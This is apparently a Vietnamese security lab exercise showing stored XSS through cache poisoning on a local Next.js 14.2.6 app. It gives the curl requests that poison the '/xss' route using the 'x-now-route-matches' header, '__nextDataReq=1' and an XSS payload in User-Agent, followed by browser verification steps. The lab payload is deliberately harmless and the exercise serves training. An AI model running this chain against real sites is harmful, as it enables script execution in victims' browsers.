# CP2 — Câu 2: Stored XSS qua Cache Poisoning

## Mục tiêu

Chứng minh route `/xss` có thể phát lại HTML do attacker kiểm soát cho một
browser nạn nhân và browser thực thi payload đó trong origin của victim.

CP2 là bài độc lập với CP1: chỉ dùng `/xss`, header `User-Agent` và marker DOM
`data-lab07-xss`. Không dùng marker hay evidence của `/dos`.

Payload cố định của lab chỉ đặt thuộc tính trên chính document; không đọc dữ
liệu nhạy cảm và không gửi network request ra ngoài:

```html
<img src=x onerror="document.documentElement.dataset.lab07Xss='executed'">
```

## Chuẩn bị

Khởi động bản dễ tổn thương và tạo trạng thái cache mới cho **riêng câu 2**:

```bash
cd lab/lab07-nextjs-cache-chain
./script.sh up 14.2.6
./script.sh reset
```

## Bước 1 — Baseline và nguồn attacker-controlled

Gửi một `User-Agent` vô hại tới `/xss`:

```bash
curl -i --fail \
  -H 'User-Agent: CP2-XSS-BASELINE' \
  http://127.0.0.1:3007/xss
```

Xác nhận response là HTML, không shared-cache và phần tử
`id="announcement"` chứa `CP2-XSS-BASELINE`. Đây là bằng chứng rằng
`User-Agent` đi vào nội dung route.

Route này cố ý dùng unsafe HTML sink cho mục đích đào tạo. Giá trị baseline chỉ
là text nên chưa chứng minh XSS; mục tiêu tiếp theo là cache replay khiến giá
trị attacker-controlled đến với browser sạch.

## Bước 2 — Poison bằng payload cục bộ

Gửi crafted data request. Giữ nguyên shell quoting của payload:

```bash
curl -i --fail \
  -H 'x-now-route-matches: 1' \
  -H "User-Agent: <img src=x onerror=\"document.documentElement.dataset.lab07Xss='executed'\">" \
  'http://127.0.0.1:3007/xss?__nextDataReq=1'
```

Response poison phải có:

| Trường | Kỳ vọng |
| --- | --- |
| `Content-Type` | `application/json` |
| `Cache-Control` | chứa `s-maxage=1, stale-while-revalidate` |
| `pageProps.announcementHtml` | payload `<img …>` của lab |
| `pageProps.renderId` | UUID để đối chiếu clean request |

Lưu raw response và gọi UUID đó là `XSS_POISON_RENDER_ID`.

## Bước 3 — Browser nạn nhân nhận replay và thực thi payload

Ngay sau bước 2, mở **một browser local** tại URL sạch sau, không thêm header
hoặc query attack:

```text
http://127.0.0.1:3007/xss
```

Mở DevTools Console của chính tab đó và chạy:

```js
document.documentElement.dataset.lab07Xss
```

PASS khi kết quả là:

```text
"executed"
```

Trong Network panel của cùng request `/xss`, lưu response/header để chứng minh:

- request URL sạch, không có `__nextDataReq` hoặc `x-now-route-matches`;
- response có `Content-Type: text/html`;
- body replay `announcementHtml` và `renderId` bằng poison response.

Payload xuất hiện dưới dạng text, hoặc chỉ nằm trong JSON với MIME JSON, không
được tính là XSS thành công. DOM flag `executed` mới là bằng chứng browser đã
parse và thực thi payload.

## Kiểm tra tự động (tuỳ chọn)

Runner kiểm tra phần HTTP của chain và lưu raw response:

```bash
./script.sh reset
./script.sh run-xss
```

Kết quả cần có:

```json
{
  "nativeReplay": true,
  "replayServedAsHtml": true
}
```

`replayServedAsHtml: true` xác nhận clean response replay payload với
`Content-Type` HTML ở tầng HTTP. Nó không thay thế evidence DevTools rằng DOM
flag trong browser thực sự là `executed`.

## Bài nộp và kết luận

Nộp baseline response, poison response, Network evidence của clean browser
request và kết quả Console. Giải thích riêng hai điều kiện:

1. cache poisoning phát lại response attacker-controlled cho request sạch;
2. unsafe HTML sink biến nội dung được phát lại thành markup thực thi được.

Thiếu một trong hai điều kiện thì không kết luận Stored XSS thành công.
